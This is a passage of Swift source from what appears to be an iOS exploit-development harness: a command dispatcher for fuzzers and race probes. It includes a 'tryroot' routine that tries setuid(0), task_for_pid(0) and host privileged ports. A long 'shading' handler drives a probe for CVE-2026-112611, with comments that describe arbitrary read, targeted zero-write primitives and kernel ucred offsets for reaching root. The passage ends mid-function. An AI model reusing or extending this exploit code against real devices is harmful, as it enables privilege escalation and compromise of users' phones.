        case "anefuzz": out = cmdANEFuzz(args: Array(parts.dropFirst()))
        case "anemap": out = cmdANEMap(args: Array(parts.dropFirst()))
        case "iomap": out = cmdIOMap(args: Array(parts.dropFirst()))
        case "anetype": out = cmdANEType(args: Array(parts.dropFirst()))
        case "aneasync": out = cmdANEAync(args: Array(parts.dropFirst()))
        case "anecall": out = cmdANECall(args: Array(parts.dropFirst()))
        case "anecseq": out = cmdANECSeq(args: Array(parts.dropFirst()))
        case "aneprobe": out = cmdANEProbe(args: Array(parts.dropFirst()))
        case "aneprog": out = cmdANEProg(args: Array(parts.dropFirst()))
        case "anepdesc": out = cmdANEPDesc(args: Array(parts.dropFirst()))
        case "surfhunt": out = cmdSurfHunt(args: Array(parts.dropFirst()))
        case "clcdfuzz": out = cmdCLCDFuzz(args: Array(parts.dropFirst()))
        case "scalerfuzz": out = cmdScalerFuzz(args: Array(parts.dropFirst()))
        case "imffuzz": out = cmdIMFFuzz(args: Array(parts.dropFirst()))
        case "imfbringup": out = cmdIMFBringup(args: Array(parts.dropFirst()))
        case "imfrace": out = cmdIMFRace(args: Array(parts.dropFirst()))
        case "imfrace5": out = cmdIMFRace5(args: Array(parts.dropFirst()))
        case "imfrace5b": out = cmdIMFRace5b(args: Array(parts.dropFirst()))
        case "fuzzsvc": out = cmdFuzzSvc(args: Array(parts.dropFirst()))
        case "cfuzz": out = cmdContentFuzz(args: Array(parts.dropFirst()))
        case "svcscan": out = cmdSvcScan(args: Array(parts.dropFirst()))
        case "selsweep": out = cmdSelSweep(args: Array(parts.dropFirst()))
        case "jrace": out = cmdJRace(args: Array(parts.dropFirst()))
        case "bgrace": out = cmdBGRace(args: Array(parts.dropFirst()))
        case "madvprobe": out = cmdMadvProbe(args: Array(parts.dropFirst()))
        case "gcprobe": out = cmdGCProbe(args: Array(parts.dropFirst()))
        case "avcfuzz": out = cmdAVCFuzz(args: Array(parts.dropFirst()))
        case "necpfuzz":
            out = NECPProbe.run().joined(separator: "\n") + "\n"
        case "ipcfuzz":
            let ia = Array(parts.dropFirst())
            let ops = ia.count > 0 ? (Int(ia[0]) ?? 2500) : 2500
            let th = ia.count > 1 ? (Int(ia[1]) ?? 2) : 2
            let clampedTh = max(1, min(th, 6))
            out = IpcPortProbe.run(ops: ops, threads: clampedTh).joined(separator: "\n") + "\n"
        case "ipclong":
            let ia = Array(parts.dropFirst())
            if ia.first == "stop" {
                out = IpcLongRun.stop().joined(separator: "\n") + "\n"
            } else if ia.first == "status" {
                out = IpcLongRun.statusLines().joined(separator: "\n") + "\n"
            } else if ia.first == "tail" {
                let n = ia.count > 1 ? (Int(ia[1]) ?? 30) : 30
                out = IpcLongRun.tail(lines: n).joined(separator: "\n") + "\n"
            } else {
                let mins = ia.count > 0 ? (Int(ia[0]) ?? 480) : 480
                let ops = ia.count > 1 ? (Int(ia[1]) ?? 40_000) : 40_000
                let th = ia.count > 2 ? (Int(ia[2]) ?? 6) : 6
                out = IpcLongRun.start(minutes: mins, ops: ops, threads: th).joined(separator: "\n") + "\n"
            }
        case "ipc1race":
            let ia = Array(parts.dropFirst())
            let secs = ia.count > 0 ? (Int(ia[0]) ?? 30) : 30
            let th = ia.count > 1 ? (Int(ia[1]) ?? 4) : 4
            out = IpcRace1.run(seconds: secs, threads: th).joined(separator: "\n") + "\n"
        case "portcount":
            // Report actual IPC entry table size via mach_port_space_basic_info
            // so ipc1race's burst can be sized to exceed the table capacity.
            // iisb_table_size = allocated slots; iisb_table_inuse = used slots.
            var binfo = ipc_info_space_basic_t()
            let pckr = mach_port_space_basic_info(mach_task_self_, &binfo)
            if pckr == KERN_SUCCESS {
                let tableSize = binfo.iisb_table_size
                let inUse = binfo.iisb_table_inuse
                let headroom = tableSize > inUse ? tableSize - inUse : 0
                out = "portcount: table_size=\(tableSize) in_use=\(inUse) headroom=\(headroom)\n"
                    + "burst_needed: \(headroom + 128) ports to reliably trigger grow\n"
            } else {
                out = "portcount: mach_port_space_basic_info kr=\(pckr)\n"
            }
        case "dupertest":
            out = DuperLeadsProbe.run().joined(separator: "\n") + "\n"
        case "astcfuzz":
            let a = Array(parts.dropFirst())
            let sub = a.first ?? "astc_vectors"
            let lim = a.count > 1 ? (Int(a[1]) ?? 40) : 40
            out = AstcProbe.run(subdir: sub, limit: lim).joined(separator: "\n") + "\n"
        case "fivetrack": out = cmdFiveTrack(args: Array(parts.dropFirst()))
        case "tracetail": out = cmdTraceTail(args: Array(parts.dropFirst()))
        case "reuseprobe": out = cmdReuseProbe(args: Array(parts.dropFirst()))
        case "iosleak6": out = cmdIOSLeak6(args: Array(parts.dropFirst()))
        case "ios34": out = cmdIOS34(args: Array(parts.dropFirst()))
        case "f1test": out = cmdF1Test(args: Array(parts.dropFirst()))
        case "selftest": out = cmdSelfTest()
        case "sysctl": out = cmdSysctl(args: Array(parts.dropFirst()))
        case "ksysfuzz": out = cmdKSysFuzz(args: Array(parts.dropFirst()))
        case "env":
            out = ProcessInfo.processInfo.environment
                .map { "\($0.key)=\($0.value)" }.sorted().joined(separator: "\n") + "\n"
        case "echo": out = parts.dropFirst().joined(separator: " ") + "\n"
        case "quit": finish(); return
        default:
            out = "builtin: unknown command '\(parts[0])' (try 'help')\n"
        }
        if !out.isEmpty { emit(out) }
    }

    private func cmdHelper(args: [String]) -> String {
        let sub = args.first ?? "status"
        switch sub {
        case "start":
            NotificationCenter.default.post(name: .spbyStartHelper, object: nil)
            if SPBYHelperControl.isServing?() == true {
                return "helper: already serving SPTM on :5350\n"
            }
            return "helper: start posted — SPTM listener should bind :5350\n"
        case "status":
            if SPBYHelperControl.isServing?() == true {
                return "helper: serving SPTM on :5350\n"
            }
            return "helper: not serving (run 'helper start' or tap Start helper in app)\n"
        default:
            return "helper: start|status\n"
        }
    }

    private func cmdID() -> String {
        let uid = getuid(), euid = geteuid(), gid = getgid()
        var s = "uid=\(uid)(\(pwName(uid))) euid=\(euid)(\(pwName(euid))) " +
                "gid=\(gid)(\(grName(gid)))\n"
        if uid != 0 {
            s += "(not root — stage C's kernel-write ucred patch has not landed)\n"
        }
        return s
    }

    /// The honest root probe: setuid(0) from a mobile process fails on
    /// iOS 27.x (the kernel denies it without the ucred patch). Reports
    /// the REAL outcome and what is missing — no fake success.
    private func cmdUID0() -> String {
        let before = getuid()
        let rc = setuid(0)
        if rc == 0 && getuid() == 0 {
            return "uid \(before) → 0 — the ucred patch is live\n"
        }
        let err = String(cString: strerror(errno))
        return """
            setuid(0) → rc=\(rc), errno=\(errno) (\(err)); getuid() still \(getuid())
            On iOS 27.x a mobile process cannot setuid(0) from userspace. Root here
            requires the stage-C kernel write primitive to patch this proc's ucred
            (proc →+0x18→ p_proc_ro →+0x28→ p_ucred; cr_uid +0x18 / cr_ruid +0x1c /
            cr_svuid +0x20 → 0 — offsets_27.0.1.json). The primitive is the open
            research milestone (§4E), not a flag we can flip from userspace.
            """
            .appending("\n")
    }

    /// Independent privilege probes — not the SPTM/stage plan. Exercises every
    /// userspace/Mach angle that could flip creds without a kernel write primitive.
    private func cmdTryRoot() -> String {
        var lines: [String] = ["tryroot — off-book probes (uid=\(getuid()) euid=\(geteuid()))"]
        func note(_ s: String) { lines.append("  " + s) }

        let su = setuid(0); note("setuid(0) rc=\(su) errno=\(errno) uid=\(getuid())")
        let se = seteuid(0); note("seteuid(0) rc=\(se) errno=\(errno) euid=\(geteuid())")
        _ = seteuid(getuid())
        let sr = setreuid(0, 0); note("setreuid(0,0) rc=\(sr) errno=\(errno) uid=\(getuid())")

        let paths = ["/var/root", "/var/root/.", "/private/var/root",
                     "/usr/libexec/sshd", "/etc/sudoers"]
        for p in paths {
            let fd = open(p, O_RDONLY)
            if fd >= 0 {
                note("open(\(p)) OK fd=\(fd) — unexpected")
                close(fd)
            } else {
                note("open(\(p)) errno=\(errno)")
            }
        }

        guard let lib = dlopen("/usr/lib/libSystem.B.dylib", RTLD_LAZY),
              let fTask = dlsym(lib, "mach_task_self_"),
              let fTfp = dlsym(lib, "task_for_pid"),
              let fHost = dlsym(lib, "mach_host_self"),
              let fHsp = dlsym(lib, "host_get_special_port") else {
            note("mach: dlsym failed")
            return lines.joined(separator: "\n") + "\n"
        }
        defer { dlclose(lib) }
        typealias TFP = @convention(c) (UInt32, Int32, UnsafeMutablePointer<UInt32>?) -> Int32
        typealias HSP = @convention(c) (UInt32, Int32, UnsafeMutablePointer<UInt32>?) -> Int32
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
        let host = fHost.assumingMemoryBound(to: UInt32.self).pointee
        let tfp = unsafeBitCast(fTfp, to: TFP.self)
        let hsp = unsafeBitCast(fHsp, to: HSP.self)

        for pid: Int32 in [0, 1, getpid()] {
            var port: UInt32 = 0
            let kr = tfp(task, pid, &port)
            note(String(format: "task_for_pid(%d) kr=0x%x port=0x%x", pid, kr, port))
        }
        for (name, which): (String, Int32) in [("HOST_PRIV", 1), ("HOST_LOCAL", 2)] {
            var port: UInt32 = 0
            let kr = hsp(host, which, &port)
            note(String(format: "host_get_special_port(%@) kr=0x%x port=0x%x", name, kr, port))
        }

        if getuid() == 0 {
            lines.insert("*** uid 0 observed ***", at: 1)
        } else {
            note("verdict: still uid \(getuid()) — no userspace/Mach shortcut on this build")
        }
        return lines.joined(separator: "\n") + "\n"
    }

    /// peekmem HEXADDR [NQWORDS] — read NQWORDS 8-byte words at HEXADDR in
    /// this process's address space via vm_read_overwrite (a bad address
    /// returns a kern return code instead of crashing the app). The shared
    /// cache — including its dyld-dirtied rw- pages — is mapped in every
    /// process, so a landed out-of-process write is visible here.
    private func cmdPeekMem(args: [String]) -> String {
        guard let first = args.first else {
            return "usage: peekmem HEXADDR [NQWORDS (1..32, default 2)]\n"
        }
        let hex = first.lowercased().hasPrefix("0x") ? String(first.dropFirst(2)) : first
        guard let addr = UInt64(hex, radix: 16) else {
            return "peekmem: bad address: \(first)\n"
        }
        let n = args.count > 1 ? (UInt64(args[1]) ?? 2) : 2
        let words = min(max(n, 1), 32)
        var lines: [String] = []
        var cur = addr
        for _ in 0..<words {
            var buf = [UInt64](repeating: 0, count: 1)
            var outSize: vm_size_t = 0
            let kr = buf.withUnsafeMutableBytes { raw -> kern_return_t in
                vm_read_overwrite(mach_task_self_, vm_address_t(cur), 8,
                                  vm_address_t(UInt(bitPattern: raw.baseAddress)),
                                  &outSize)
            }
            if kr != KERN_SUCCESS {
                lines.append(String(format: "%012llx: UNREADABLE kr=%d\n", cur, kr))
                break
            }
            lines.append(String(format: "%012llx: %016llx\n", cur, buf[0]))
            cur += 8
        }
        return lines.joined()
    }

    /// cgbias — print THIS process's view of the shared-cache slide by
    /// dlsym'ing a known CoreGraphics symbol (unslid 0x183c43f34 on the
    /// 24A446 cache). If different processes report different biases on
    /// one boot, the cache slide is per-process and cross-process address
    /// math must use each side's own bias.
    private func cmdCGBias(args: [String]) -> String {
        let h = dlopen("/System/Library/Frameworks/CoreGraphics.framework/CoreGraphics", RTLD_LAZY)
        guard let h = h else {
            return "cgbias: dlopen CoreGraphics failed: " +
                   String(cString: dlerror()) + "\n"
        }
        guard let p = dlsym(h, "CGColorSpaceCreateDeviceGray") else {
            return "cgbias: dlsym failed: " + String(cString: dlerror()) + "\n"
        }
        let runtime = UInt64(UInt(bitPattern: p))
        let unslid: UInt64 = 0x183c43f34
        let slide = runtime - unslid
        return String(format: "cgsym runtime %#llx unslid %#llx -> slide %#llx (delta %#llx)\n",
                      runtime, unslid, slide, runtime - unslid)
    }

    /// shading — CVE-2026-112611 app-driven probe loop (see ShadingSelftest.swift).
    ///   shading [BASEHEX] [COUNT] [BASESLOT] [R] [PAD] [nosave]
    /// Defaults: BASESLOT=93 (in-process map), COUNT=3, R=95, PAD=100.
    private func cmdShading(args: [String]) -> String {
        func hex(_ s: String) -> UInt64? {
            UInt64(s.lowercased().hasPrefix("0x") ? String(s.dropFirst(2)) : s,
                   radix: 16)
        }
        if args.first == "sent" {
            let r = args.count > 1 ? (Int(args[1]) ?? 96) : 96
            let top = args.count > 2 ? (Int(args[2]) ?? 95) : 95
            return ShadingSelftest.runSentinel(r: r, topSlot: top)
        }
        if args.first == "rd" {
            // shading rd <ABSOLUTEHEX>            — read *(ABS) via the
            //                                        fault-address channel
            // shading rd rel <+/-OFFSETHEX>        — read *(fp+OFFSET); OFFSET
            //                                        is fp-relative, e.g. -0x2f8
            // Both self-calibrate the draw fp from an in-band trap, so no
            // stale absolute from a previous (different-thread) command.
            if args.count > 1, args[1] == "rel" {
                let raw = args.count > 2 ? args[2] : "0"
                let neg = raw.hasPrefix("-")
                let mag = hex(neg ? String(raw.dropFirst()) : raw) ?? 0
                let off = neg ? -Int64(bitPattern: mag) : Int64(bitPattern: mag)
                return ShadingSelftest.runReadSelf(target: UInt64(bitPattern: off),
                                                   relative: true)
            }
            guard args.count > 1, let t = hex(args[1]) else {
                return "usage: shading rd <ABSOLUTEHEX> | shading rd rel <+/-OFFSETHEX>\n"
            }
            return ShadingSelftest.runReadSelf(target: t, relative: false)
        }
        if args.first == "fm" {
            guard args.count > 1, let target = hex(args[1]) else {
                return "usage: shading fm TARGETHEX [COUNT] [FPOFFHEX]\n"
            }
            let count: UInt64 = args.count > 2 ? (UInt64(args[2]) ?? 3) : 3
            let off: UInt64 = args.count > 3 ? (hex(args[3]) ?? 0x840) : 0x840
            return ShadingSelftest.runFakeMesh(readTarget: target, count: count,
                                               fpOff: off)
        }
        if args.first == "fm3" || args.first == "fm4" || args.first == "fm5" {
            // fm3 M T [C]: fm map + fm2 marker extras, fm-verified records.
            // fm4 M T [C]: same but records value = slot(60) (fm2-style).
            // fm5 M T [S] [B]: same but out[60..62] = slot(36) (fm2 src-window
            //                  ptrs); optional snapshot dollar: S=1 stores the
            //                  post-draw frame scan (write-field diffing).
            let m: UInt64 = args.count > 1 ? (hex(args[1]) ?? 0) : 0
            let t: UInt64 = args.count > 2 ? (hex(args[2]) ?? 0) : 0
            let s = args.count > 3 && args[3] == "1"
            let b: UInt64 = args.count > 4 ? (hex(args[4]) ?? 3) : 3
            return ShadingSelftest.runFakeMesh3(
                marker: m, readTarget: t, count: 3,
                recordsSlot60: args.first == "fm4",
                srcSlot36: args.first == "fm5",
                bound: b, snap: s)
        }
        if args.first == "fm2" {
            // fm2 [MARKERHEX] [BOUNDHEX] — bound sweeps mesh+0x48 per fire
            let m: UInt64 = args.count > 1 ? (hex(args[1]) ?? 0x0000414243444546)
                                           : 0x0000414243444546
            let b: UInt64 = args.count > 2 ? (hex(args[2]) ?? 0x101) : 0x101
            return ShadingSelftest.runFM2Write(marker: m, bound: b)
        }
        if args.first == "fm9" {
            // fm9 [BOUNDHEX] [SPANHEX] [FPOFFHEX] — frame scan: every out-slot
            // gets a unique searchable value (V_k = 0x1000+k), the draw runs
            // with the fault trap, and the journaled frame dump maps out[k] to
            // its real fp-relative address.
            let b: UInt64 = args.count > 1 ? (hex(args[1]) ?? 0x101) : 0x101
            let s: Int    = args.count > 2 ? Int(hex(args[2]) ?? 0x4000) : 0x4000
            let o: UInt64 = args.count > 3 ? (hex(args[3]) ?? 0x970) : 0x970
            return ShadingSelftest.runFM2Write(bound: b, paramsSlot: 85,
                                               count: 1, fpOff: o,
                                               spanBytes: s,
                                               scanMode: true)
        }
        if args.first == "fm17" {
            // fm17 REL — span-start discriminator: out[45..50]=0x1000,
            // out[51]=0xdeadbeef, records=fp+REL. far=0x1000 => span 0 runs;
            // far=0xdeadbeef => the loop starts at span 2.
            let rel: Int64 = args.count > 1 ? (Int64(args[1]) ?? 0) : 0
            return ShadingSelftest.runFM2Write(bound: 0x101, paramsSlot: 85,
                                               count: 1, fpOff: 0x970,
                                               spanBytes: 0x4000, safeRecords: true,
                                               ptrScale: 7, recordsPtrRel: rel,
                                               probe2: true)
        }
        if args.first == "fm18" {
            // fm18 MARKER [BOUND] [SCALE] [PTRSCALE] [BASE] [CAP] — write-side probe.
            // records = out[36] (fp-relative, the raw path), so the fill gives
            // src[j] = BASE + SCALE*out[36+j]. With MARKER set to the address of
            // a *mapped* slot that itself holds MARKER, every copy loads from a
            // live page, so the 0x30-byte vertex store at mesh1 + 72*vertex
            // really lands. A later peekmem at fp-0x5a0 reads the write back,
            // and which vertices carry it says where the loop started.
            let m: UInt64 = args.count > 1 ? (hex(args[1]) ?? 0x414243444546) : 0x414243444546
            let b: UInt64 = args.count > 2 ? (hex(args[2]) ?? 3) : 3
            let sc: UInt64 = args.count > 3 ? (hex(args[3]) ?? 1) : 1
            let ps: UInt64 = args.count > 4 ? (hex(args[4]) ?? 7) : 7
            let bs: UInt64 = args.count > 5 ? (hex(args[5]) ?? 0) : 0
            let cap: Int   = args.count > 6 ? Int(hex(args[6]) ?? 0) : 0
            return ShadingSelftest.runFM2Write(marker: m, bound: b, paramsSlot: 85,
                                               count: 1, fpOff: 0x970,
                                               spanBytes: 0x4000, safeRecords: true,
                                               ptrScale: ps, meshScale: sc,
                                               meshBase: bs, recordsPtrRel: -760,
                                               capBytes: cap)
        }
        if args.first == "fmw" {
            // fmw probe [BOUND]        — zero-dword write to a pattern heap buffer
            // fmw <TARGET> [BOUND]     — zero-dword write to absolute TARGET
            // Surviving-write attempt: scale=0 makes every phase-2 copy source
            // the same mapped base, so the records read-walk cannot fault; the
            // span store base is out[95], so with a small BOUND the loop performs
            // `str wzr,[out95+0xc+16*span]` without running off the frame.
            var target: UInt64 = 0
            var probe = false
            var bi = 1
            if args.count > 1, args[1] == "probe" { probe = true; bi = 2 }
            else { target = hex(args.count > 1 ? args[1] : "0") ?? 0 }
            let b: UInt64 = args.count > bi ? (hex(args[bi]) ?? 3) : 3
            return ShadingSelftest.runFM2Write(bound: b, paramsSlot: 85,
                                               count: 1, fpOff: 0x970,
                                               spanBytes: 0x4000, safeRecords: true,
                                               ptrScale: 7,
                                               meshScale: 0, meshBase: 0x1934241a4,
                                               recordsPtrRel: -0x2f8,
                                               paramsBase: probe ? nil : (target &- 0xc),
                                               probeWrite: probe, probeOff: 0xc)
        }
        if args.first == "fmx" {
            // fmx [BOUND] [RECVAL] — fault at the FIRST phase-2 read
            // (span 0, vertex 0) by making record[0] point at RECVAL
            // (default 0, unmapped). Only span-0's `str wzr,[x22,#0xc]` and
            // record-index stores have run, so the fault-time FRAME shows
            // whether those writes already hit the out[] control slots.
            let b: UInt64 = args.count > 1 ? (hex(args[1]) ?? 1) : 1
            let rv: UInt64 = args.count > 2 ? (hex(args[2]) ?? 0) : 0
            var vals = [UInt64](repeating: 0x1934241a4, count: 9)
            vals[0] = rv
            return ShadingSelftest.runFM2Write(bound: b, paramsSlot: 85,
                                               count: 1, fpOff: 0x970,
                                               spanBytes: 0x4000, safeRecords: true,
                                               ptrScale: 7,
                                               meshScale: 1, meshBase: 0,
                                               recordsPtrRel: -760,
                                               recordVals: vals)
        }
        if args.first == "fm21" {
            // fm21 V [BOUND] [CAP]        — plant out[95] = absolute V.
            // fm21 rel OFF [BOUND] [CAP]  — plant out[95] = leak + OFF, so the
            //   span-write target is correct for the live launch (no stale
            //   absolute from a previous launch). If the span store base is
            //   out[95], the fault/write address is V + 0xc + 16*span; a mapped
            //   V turns `str wzr,[x22,#0xc]` into a real 4-byte zero write at V.
            var pb: UInt64? = nil
            var pbr: Int64? = nil
            var probe = false
            var bi = 2
            if args.count > 1, args[1] == "rel" {
                let raw = args.count > 2 ? args[2] : "0"
                let neg = raw.hasPrefix("-")
                let mag = hex(neg ? String(raw.dropFirst()) : raw) ?? 0
                pbr = neg ? -Int64(bitPattern: mag) : Int64(bitPattern: mag)
                bi = 3
            } else if args.count > 1, args[1] == "probe" {
                // fm21 probe [BOUND] [CAP] — pattern-fill a heap buffer, plant
                // out[95] = probeAddr-0xc, and read the buffer back after the
                // fault: the low 4 bytes of probe[0], probe[2], probe[4], ...
                // must be zeroed by the real span store.
                probe = true
            } else {
                pb = args.count > 1 ? (hex(args[1]) ?? 0) : 0
            }
            let b: UInt64 = args.count > bi ? (hex(args[bi]) ?? 0x101) : 0x101
            let cap: Int   = args.count > bi + 1 ? Int(hex(args[bi + 1]) ?? 0) : 0
            return ShadingSelftest.runFM2Write(bound: b, paramsSlot: 85,
                                               count: 1, fpOff: 0x970,
                                               spanBytes: 0x4000, safeRecords: true,
                                               ptrScale: 7,
                                               meshScale: 1, meshBase: 0,
                                               recordsPtrRel: -760,
                                               recordVals: (3...11).map { _ in 0x1934241a4 },
                                               capBytes: cap, paramsBase: pb,
                                               paramsBaseRel: pbr,
                                               probeWrite: probe)
        }
        if args.first == "fm20" {
            // fm20 [BOUND] [CAP] [R0..R8] — explicit per-record sources. Each
            // Ri is the i-th entry of the records array at out[36], so the fill
            // computes src[i] = Ri and vertex 3*span+i copies from exactly that
            // address. All-zero Ri makes src[i] = 0, which faults the copy at
            // that vertex with far=0: a per-vertex "did we get here" probe.
            let b: UInt64 = args.count > 1 ? (hex(args[1]) ?? 4) : 4
            let cap: Int   = args.count > 2 ? Int(hex(args[2]) ?? 0) : 0
            let vals: [UInt64] = (3...11).map { i in
                args.count > i ? (hex(args[i]) ?? 0) : 0
            }
            return ShadingSelftest.runFM2Write(bound: b, paramsSlot: 85,
                                               count: 1, fpOff: 0x970,
                                               spanBytes: 0x4000, safeRecords: true,
                                               ptrScale: 7,
                                               meshScale: 1, meshBase: 0,
                                               recordsPtrRel: -760,
                                               recordVals: vals,
                                               capBytes: cap)
        }
        if args.first == "fm19" {
            // fm19 [BOUND] [SCALE] [CAP] — record-index ramp. out[36+i] holds
            // 0x1934241a4 + 8i (nine mapped code addresses, all distinct), so
            // every vertex payload names the records[] index that produced it.
            // One fire therefore maps the whole fill->copy->vertex chain.
            let b: UInt64 = args.count > 1 ? (hex(args[1]) ?? 4) : 4
            let sc: UInt64 = args.count > 2 ? (hex(args[2]) ?? 1) : 1
            let cap: Int   = args.count > 3 ? Int(hex(args[3]) ?? 0) : 0
            return ShadingSelftest.runFM2Write(bound: b, paramsSlot: 85,
                                               count: 1, fpOff: 0x970,
                                               spanBytes: 0x4000, safeRecords: true,
                                               ptrScale: 7, rampMarkers: true,
                                               meshScale: sc,
                                               meshBase: 0, recordsPtrRel: -760,
                                               capBytes: cap)
        }
        if args.first == "fmr" {
            // fmr <+/-OFFSETHEX> — self-consistent arbitrary-qword read on the
            // validated runFM2Write frame (leak→draw fp = 0xbd0 on this build).
            // [mesh+0x50] = fp+OFFSET, so records[6] = *(fp+OFFSET+0x30) is read
            // and dereferenced: `far` *is* the qword at fp+OFFSET+0x30. OFFSET is
            // signed and fp-relative, so it survives the per-command thread-stack
            // move that defeats the absolute fm16 form.
            let raw = args.count > 1 ? args[1] : "0"
            let neg = raw.hasPrefix("-")
            let mag = hex(neg ? String(raw.dropFirst()) : raw) ?? 0
            let rel = neg ? -Int64(bitPattern: mag) : Int64(bitPattern: mag)
            return ShadingSelftest.runFM2Write(marker: 0x0000414243444546,
                                               bound: 0x101, paramsSlot: 85,
                                               count: 3, fpOff: 0x970,
                                               spanBytes: 0x4000, safeRecords: true,
                                               ptrScale: 7, meshScale: 1,
                                               recordsPtrRel: rel)
        }
        if args.first == "fm16" {
            // fm16 ADDR [BOUND] — absolute-address read: [mesh+0x50]=ADDR, so
            // far = *(ADDR + 0x30) (index 6).
            let a: UInt64 = args.count > 1 ? (hex(args[1]) ?? 0) : 0
            let bd: UInt64 = args.count > 2 ? (hex(args[2]) ?? 0x101) : 0x101
            let sc: UInt64 = args.count > 3 ? (hex(args[3]) ?? 1) : 1
            return ShadingSelftest.runFM2Write(bound: bd, paramsSlot: 85,
                                               count: 1, fpOff: 0x970,
                                               spanBytes: 0x4000, safeRecords: true,
                                               ptrScale: 7, meshScale: sc,
                                               recordsPtr: a)
        }
        if args.first == "fm15" {
            // fm15 REL [BOUND] — two-level read: [mesh+0x50] = fp+REL, so the
            // copy loop's src = *(fp+REL + 8*i) for record index i. The fault
            // time `far` is the qword stored at the target, which both
            // demonstrates an arbitrary read and pins down the surviving loop
            // index (REL=-0x2c8: marker => index 0, 1.0 => index 6).
            let rel: Int64 = args.count > 1 ? (Int64(args[1]) ?? 0) : 0
            let bd: UInt64 = args.count > 2 ? (hex(args[2]) ?? 0x101) : 0x101
            // SCALE makes the src address = scale * qword: any value > 2^31
            // times 2^16 lands outside the 47-bit user VA, so a mapped
            // pointer still faults and `far >> shift` recovers it exactly.
            let sc: UInt64 = args.count > 3 ? (hex(args[3]) ?? 1) : 1
            return ShadingSelftest.runFM2Write(bound: bd, paramsSlot: 85,
                                               count: 1, fpOff: 0x970,
                                               spanBytes: 0x4000, safeRecords: true,
                                               ptrScale: 7, meshScale: sc,
                                               recordsPtrRel: rel)
        }
        if args.first == "fm14" {
            // fm14 SCALE BASE BOUND RECSLOT [PTRSCALE] [FPOFF] — override mesh
            // field values so the phase-2 src arithmetic is measured, not
            // assumed. Records array is out[60..69] (all 7*slot(36) plants).
            let sc: UInt64 = args.count > 1 ? (hex(args[1]) ?? 1) : 1
            let bs: UInt64 = args.count > 2 ? (hex(args[2]) ?? 0) : 0
            let bd: UInt64 = args.count > 3 ? (hex(args[3]) ?? 0x101) : 0x101
            let rs: Int    = args.count > 4 ? Int(hex(args[4]) ?? 60) : 60
            let ps: UInt64 = args.count > 5 ? (hex(args[5]) ?? 7) : 7
            let o: UInt64  = args.count > 6 ? (hex(args[6]) ?? 0x970) : 0x970
            return ShadingSelftest.runFM2Write(bound: bd, paramsSlot: 85,
                                               count: 1, fpOff: o,
                                               spanBytes: 0x4000, safeRecords: true,
                                               ptrScale: ps, meshScale: sc,
                                               meshBase: bs, recordsSlot: rs)
        }
        if args.first == "fm13" {
            // fm13 [VARIANT] [BOUND] [COUNT] [SPAN] [FPOFF] — ramp-shape probe.
            // out[60] is a small unmapped pointer, so a fault == "phase 2 ran";
            // the variant only changes how the nine out[36..44] values vary.
            let v: Int    = args.count > 1 ? Int(hex(args[1]) ?? 0) : 0
            let b: UInt64 = args.count > 2 ? (hex(args[2]) ?? 0x101) : 0x101
            let c: Int    = args.count > 3 ? Int(hex(args[3]) ?? 1) : 1
            let s: Int    = args.count > 4 ? Int(hex(args[4]) ?? 0x4000) : 0x4000
            let o: UInt64 = args.count > 5 ? (hex(args[5]) ?? 0x970) : 0x970
            return ShadingSelftest.runFM2Write(bound: b, paramsSlot: 85,
                                               count: c, fpOff: o,
                                               spanBytes: s, safeRecords: true,
                                               ptrScale: 7, rampCode: v)
        }
        if args.first == "fm12" {
            // fm12 [N] [BOUND] [COUNT] [SPAN] [FPOFF] — N of the nine
            // out[36..44] slots carry the marker, the rest graded magnitudes.
            // Threshold search for "phase 2 runs and reads the aliased
            // records array".
            let n: Int    = args.count > 1 ? Int(hex(args[1]) ?? 9) : 9
            let b: UInt64 = args.count > 2 ? (hex(args[2]) ?? 0x101) : 0x101
            let c: Int    = args.count > 3 ? Int(hex(args[3]) ?? 1) : 1
            let s: Int    = args.count > 4 ? Int(hex(args[4]) ?? 0x4000) : 0x4000
            let o: UInt64 = args.count > 5 ? (hex(args[5]) ?? 0x970) : 0x970
            return ShadingSelftest.runFM2Write(bound: b, paramsSlot: 85,
                                               count: c, fpOff: o,
                                               spanBytes: s, safeRecords: true,
                                               ptrScale: 7, gradeMode: true,
                                               markerCount: n)
        }
        if args.first == "fm11" {
            // fm11 [BOUND] [COUNT] [SPAN] [FPOFF] — graded-magnitude probe:
            // nine values of increasing size in out[36..44], dumped at the
            // fault, to locate the divide-by-7 stage in the decode pipeline.
            let b: UInt64 = args.count > 1 ? (hex(args[1]) ?? 0x101) : 0x101
            let c: Int    = args.count > 2 ? Int(hex(args[2]) ?? 1) : 1
            let s: Int    = args.count > 3 ? Int(hex(args[3]) ?? 0x4000) : 0x4000
            let o: UInt64 = args.count > 4 ? (hex(args[4]) ?? 0x970) : 0x970
            return ShadingSelftest.runFM2Write(bound: b, paramsSlot: 85,
                                               count: c, fpOff: o,
                                               spanBytes: s, safeRecords: true,
                                               ptrScale: 7, gradeMode: true)
        }
        if args.first == "fm10" {
            // fm10 [MARKER] [BOUND] [COUNT] [SPAN] [FPOFF] — fm8 with the
            // pointer plants scaled by 7 (7*X decodes to X in the divided
            // array), so the copy loop's src values are the intended
            // addresses instead of X/7.
            let m: UInt64 = args.count > 1 ? (hex(args[1]) ?? 0x414243444546) : 0x414243444546
            let b: UInt64 = args.count > 2 ? (hex(args[2]) ?? 0x101) : 0x101
            let c: Int    = args.count > 3 ? Int(hex(args[3]) ?? 1) : 1
            let s: Int    = args.count > 4 ? Int(hex(args[4]) ?? 0x4000) : 0x4000
            let o: UInt64 = args.count > 5 ? (hex(args[5]) ?? 0x970) : 0x970
            return ShadingSelftest.runFM2Write(marker: m, bound: b, paramsSlot: 85,
                                               count: c, fpOff: o,
                                               spanBytes: s, safeRecords: true,
                                               ptrScale: 7)
        }
        if args.first == "fm8" {
            // fm8 [MARKERHEX] [BOUNDHEX] [COUNT] [SPANHEX] — fm6 with
            // records[3..7] pointed at the mapped src window so a render that
            // overshoots the count slot still survives and journals a snapshot.
            let m: UInt64 = args.count > 1 ? (hex(args[1]) ?? 0x0000414243444546)
                                           : 0x0000414243444546
            let b: UInt64 = args.count > 2 ? (hex(args[2]) ?? 0x101) : 0x101
            let c: Int    = args.count > 3 ? (Int(args[3]) ?? 3) : 3
            let s: Int    = args.count > 4 ? Int(hex(args[4]) ?? 0x4000) : 0x4000
            let o: UInt64 = args.count > 5 ? (hex(args[5]) ?? 0x970) : 0x970
            return ShadingSelftest.runFM2Write(marker: m, bound: b, paramsSlot: 85,
                                               count: c, fpOff: o,
                                               spanBytes: s, safeRecords: true)
        }
        if args.first == "fm6" {
            // fm6 [MARKERHEX] [BOUNDHEX] [COUNT] [FPOFFHEX] [SPANHEX]
